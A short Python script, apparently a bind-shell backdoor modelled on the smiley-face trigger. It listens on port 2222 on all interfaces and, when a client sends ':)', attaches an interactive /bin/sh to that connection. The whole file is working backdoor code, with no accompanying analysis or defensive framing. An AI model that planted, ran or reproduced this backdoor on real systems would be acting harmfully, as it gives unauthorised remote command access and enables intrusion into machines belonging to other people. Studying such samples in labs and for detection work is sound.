#!/usr/bin/env python3
import socket
import subprocess
import os

HOST = '0.0.0.0'
PORT = 2222
MAGIC = ':)'

print(f"[*] Backdoor listening on {HOST}:{PORT} - Send ':)' to get root shell")

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((HOST, PORT))
s.listen(1)

while True:
    conn, addr = s.accept()
    data = conn.recv(1024).decode('utf-8', errors='ignore').strip()
    if MAGIC in data:
        conn.sendall(b"Backdoor triggered! Welcome to root shell...\n")
        subprocess.Popen(["/bin/sh", "-i"], stdin=conn, stdout=conn, stderr=conn, preexec_fn=os.setsid)
    else:
        conn.sendall(b"Wrong magic string. Try sending ':)'\n")
    conn.close()